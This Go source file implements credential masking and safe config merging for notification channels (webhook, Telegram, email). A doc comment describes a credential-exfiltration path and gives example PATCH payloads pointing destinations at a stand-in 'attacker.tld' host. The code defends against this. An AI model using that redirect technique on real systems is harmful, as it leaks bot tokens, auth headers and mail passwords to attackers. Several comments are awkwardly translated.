package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for masked values. When the API echoes credentials, it replaces the real content with a value carrying this prefix,
// When the update endpoint receives a value with this prefix, it interprets it as "keep the original value in the database unchanged".
//
// Using a prefix instead of an empty string or a fixed constant is to carry a bit of identifiable information along
// (see MaskedValue), letting users tell "which bot this is" without re-pasting the key.
const MaskedPrefix = "__masked__"

// MaskedValue generates a masked value:
//
//	"__masked__"              original value too short; no hint given
//	"__masked__:...ab12cd"      keep the last 6 characters of the original value as an identifying hint
//
// Exposing only the last 6 characters is deliberate: the identifying information of a webhook URL is in the tail (e.g. the WeCom key,
// Feishu bot id), while the prefix is identical across bots and has no identifying value. The last 6 characters are insufficient
// Redact credentials, but leave enough for the configurer to recognize 'that's my group'.
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e., unchanged after being echoed by the API).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config, replacing the channel's credential fields with masked values.
//
// Unknown channel types return an empty map instead of the original config—better to let the UI show "configuration unavailable",
// Also do not dump the entire raw content that may contain credentials when the channel type is unrecognized.
// Non-credential fields are kept as-is so the UI can display them properly.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures like headers are treated as one credential as a whole: per-subkey checks require per-channel handling
		// Declaring a separate set of rules for which subkeys are credentials would add far more complexity than benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means the destination address changed, but the caller did not
// credential field stance". Return it rather than silently allowing or silently discarding credentials; see PrepareConfigUpdate for the rationale.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // Destination keys that changed
	Missing []string // Credential keys not explicitly stated
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "Target address (" + strings.Join(e.Changed, ", ") + ") has changed, please also re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + "): enter a new value, or explicitly leave blank to indicate credentials are no longer needed." +
		"The original credential is only valid for the old address; continuing to use it means handing it to the new address."
}

// PrepareConfigUpdate merges channel configuration and handles the security-sensitive case of "target address change".
//
// It replaces a bare MergeConfig on the channel update path, addressing a tested, feasible path like this:
// The target address (where messages go) and credentials (what identity sends them) are two independent sets of fields, while MergeConfig
// For "unmentioned keys", always keep the original value from the database. Thus anyone who can PATCH a channel, as long as they **only change the address,
// By saying nothing about credentials**, the server can be made to send the real credentials from the database to an endpoint controlled by the attacker:
//
//	webhook  {config:{url:"https://attacker.tld"}}  -> the original Authorization header is sent out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} -> /bot<real Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    -> after STARTTLS, hands over username and password
//
// This path is completely silent and does not rely on redirects (so rejecting cross-host redirects won't stop it),
// And it directly defeats the goal of this package's masking mechanism—"credentials are not echoed back to the browser".
//
// Rule: as soon as a destination key is changed to a new value, the caller must explicitly state its intent for **every** credential key:
//   - Provide a new value -> use the new value
//   - Explicitly passing an empty string -> this field no longer requires credentials (preserves clear semantics)
//   - Echo the mask value back as-is / simply omit this key -> reject
//
// The third is also rejected because "masked value" means exactly "reuse old credentials", and the old credentials
// Only applies to old addresses. We deliberately do not "automatically drop credentials" here—that, for optional credential fields
// (webhook's headers, email's password) will silently become "authentication is gone but the API returns 200",
// Harder to troubleshoot than an error. Better to make the operator fill it in one more time.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("Channel type %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (e.g., webhook headers is an object) embeds a masked literal,
	// This indicates the caller stuffed the \"keep original value" sentinel into the struct internals. MergeConfig only recognizes \"string
	// and with a prefix as a mask, this form is stored as-is as a normal object—the literal value really ends up in the database
	// "__masked__", subsequent authentication silently fails with no error. Better to reject it.
	//
	// This check must be placed **first**: when the address is unchanged it takes an early return, so placing it later is equivalent to
	// only covering the "change address" path (the first version made this mistake, and the tests caught it directly).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that were actually changed. A masked value means 'unchanged'.
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged, use normal merge (masked value keeps original, empty string clears, others overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// The address changed: each credential key must be explicitly addressed.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submitting a masked sentinel embedded in a non-string structure.
//
// The masking mechanism assumes "the entire value is a string". For object fields such as webhook headers,
// Masking must be applied as a whole (written as the string "__masked__") or submitted as a whole; do not stuff the sentinel inside an object
// It can neither express "keep unchanged" nor avoid being stored in the database as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("The content of field %s contains mask marker %q: this field can only be left entirely empty to keep the existing value, or submit a new value as a whole; it cannot carry a mask placeholder inside the struct",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares whether two config values are equivalent. JSON serialization is used for comparison to also handle
// Type difference — the port submitted by the frontend is number, while what is read back from the database is float64; a direct == will misjudge.
//
// "empty" must be normalized before comparison: an empty string and "key absent" are the same state in this config model,
// because MergeConfig treats an empty string as an explicit clear and directly deletes the key. Without normalization, a
// Optional destination fields that are always left blank (Telegram's base_url is the only such field: leaving it blank uses
// official address) will take this path—
//
//	On creation, base_url:"" is stored  ->  on first save, MergeConfig deletes the key
//	-> On the second save, incoming is "" and stored is missing the key, so it is judged as "address changed"
//	-> credentials are masked values -> 400 "Target address has changed, please also re-enter the credential fields"
//
// Every subsequent save fails unless the user re-pastes the Bot Token, even though they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue determines whether a configuration value is "empty".
// The criterion must match MergeConfig's clearing check (strings.TrimSpace(s) == ""),
// otherwise a gap arises where "MergeConfig thinks it should be deleted while sameConfigValue thinks it has a value."
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming onto stored, used to update channel configuration.
//
// Rule:
//   - Keys in incoming with masked values -> keep the original value from stored (the user did not change this field)
//   - Keys in incoming with an empty string value -> treated as explicit clear, delete the key
//   - Other keys -> overwrite with incoming values
//   - Keys present in stored but absent from incoming -> keep (partial update semantics)
//
// Whether an empty string counts as "clear" needs to be clarified: the frontend form submits unfilled fields as empty strings,
// If it is written as a valid value, fields meant to "leave blank to keep original" will actually be cleared.
// Explicit clearing is chosen here because when clearing a misconfigured field, the user has no other way to express it
// (dragging away a field can distinguish "not provided" from "provided empty value", but the UI does not use this distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // Masked value = unchanged, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
